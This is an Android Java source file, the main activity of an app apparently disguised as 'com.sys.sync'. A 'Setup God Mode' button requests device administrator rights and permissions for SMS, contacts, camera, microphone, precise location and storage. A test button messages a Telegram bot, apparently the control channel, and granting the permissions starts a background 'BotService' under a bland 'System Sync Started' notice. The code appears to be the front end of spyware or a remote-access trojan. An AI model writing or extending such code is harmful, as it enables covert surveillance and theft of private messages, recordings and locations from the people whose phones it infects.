package com.sys.sync;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Build;
import android.os.Bundle;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Create layout programmatically
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setPadding(50, 50, 50, 50);
        
        Button btn = new Button(this);
        btn.setText("Setup God Mode");
        btn.setAllCaps(false);
        layout.addView(btn);

        Button testBtn = new Button(this);
        testBtn.setText("Test Telegram");
        testBtn.setAllCaps(false);
        layout.addView(testBtn);

        setContentView(layout);

        // Setup Button
        btn.setOnClickListener(v -> {
            try {
                DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(DEVICE_POLICY_SERVICE);
                ComponentName admin = new ComponentName(this, DeviceAdmin.class);
                if (!dpm.isAdminActive(admin)) {
                    Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
                    intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
                    startActivity(intent);
                }

                List<String> perms = new ArrayList<>();
                perms.add(Manifest.permission.READ_SMS);
                perms.add(Manifest.permission.READ_CONTACTS);
                perms.add(Manifest.permission.CAMERA);
                perms.add(Manifest.permission.RECORD_AUDIO);
                perms.add(Manifest.permission.ACCESS_FINE_LOCATION);
                perms.add(Manifest.permission.POST_NOTIFICATIONS);
                perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
                
                if (Build.VERSION.SDK_INT >= 33) {
                    perms.add(Manifest.permission.READ_MEDIA_IMAGES);
                }

                requestPermissions(perms.toArray(new String[0]), 100);
            } catch (Exception e) {
                Toast.makeText(this, "Error: " + e.getMessage(), Toast.LENGTH_LONG).show();
            }
        });

        // Test Button
        testBtn.setOnClickListener(v -> {
            new Thread(() -> {
                try {
                    okhttp3.OkHttpClient client = new okhttp3.OkHttpClient();
                    okhttp3.RequestBody body = new okhttp3.FormBody.Builder()
                            .add("chat_id", Config.CHAT_ID)
                            .add("text", "Test from App!")
                            .build();
                    okhttp3.Request req = new okhttp3.Request.Builder()
                            .url("https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage")
                            .post(body).build();
                    okhttp3.Response res = client.newCall(req).execute();
                    String resp = res.body() != null ? res.body().string() : "No response";
                    runOnUiThread(() -> Toast.makeText(MainActivity.this, "Telegram: " + resp, Toast.LENGTH_LONG).show());
                } catch (Exception e) {
                    runOnUiThread(() -> Toast.makeText(MainActivity.this, "Error: " + e.getMessage(), Toast.LENGTH_LONG).show());
                }
            }).start();
        });
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        
        Intent svc = new Intent(this, BotService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc);
        } else {
            startService(svc);
        }
        Toast.makeText(this, "System Sync Started", Toast.LENGTH_LONG).show();
    }
}
